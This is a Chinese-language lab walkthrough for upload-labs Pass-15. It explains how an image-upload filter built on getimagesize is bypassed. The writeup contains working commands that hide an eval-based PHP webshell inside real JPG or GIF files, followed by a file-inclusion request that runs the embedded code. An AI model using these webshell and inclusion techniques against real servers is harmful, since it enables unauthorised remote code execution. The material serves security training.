# upload-labs Pass-15 getimagesize + 图片马

| 项目 | 内容 |
| --- | --- |
| 位置 | Pass-15 |
| 校验 | `getimagesize()` + `image_type_to_extension()` |
| 绕过 | **图片马 + 文件包含** |

## 一、源码

```php
function isImage($filename){
    $types = '.jpeg|.png|.gif';
    if(file_exists($filename)){
        $info = getimagesize($filename);              // ★ 检测真实图片
        $ext = image_type_to_extension($info[2]);     // 后缀由类型决定
        if(stripos($types, $ext) >= 0){
            return $ext;
        }
    }
    return false;
}

$res = isImage($temp_file);
$img_path = UPLOAD_PATH."/".rand().date().$res;       // 后缀 = 真实类型
```

**`getimagesize` 会解析文件头，纯 PHP 文件过不了。**

**而且后缀是由 `$res` 决定的，你控制不了。**

## 二、绕过：图片马

**在正常图片里塞 PHP 代码：**

```bash
# 方法一：直接追加
copy normal.jpg /b + shell.php /a shell.jpg

# 方法二：在 GIF 头后写
printf 'GIF89a<?php @eval($_POST[cmd]); ?>' > shell.gif

# 方法三：EXIF 注入
exiftool -Comment='<?php @eval($_POST[cmd]); ?>' shell.jpg
```

**上传后保存为 `.jpg`/`.gif`。**

## 三、利用：文件包含

**`.jpg` 不会被 PHP 解析。**

**需要 `include`：**

```
?filename=../upload/shell.jpg
```

**`include` 会执行文件里的 `<?php ... ?>`。**

## 四、对比 Pass-14

| | Pass-14 | **Pass-15** |
| --- | --- | --- |
| 检查 | 前 2 字节 | **`getimagesize`（完整解析）** |
| 图片马 | 容易 | **需要真实图片** |
| 后缀 | 由检测决定 | 由检测决定 |
| 都需要 | **文件包含** | **文件包含** |

## 五、一句话

> **`getimagesize` 挡得住"假图片"，挡不住"真图片里藏代码"。**
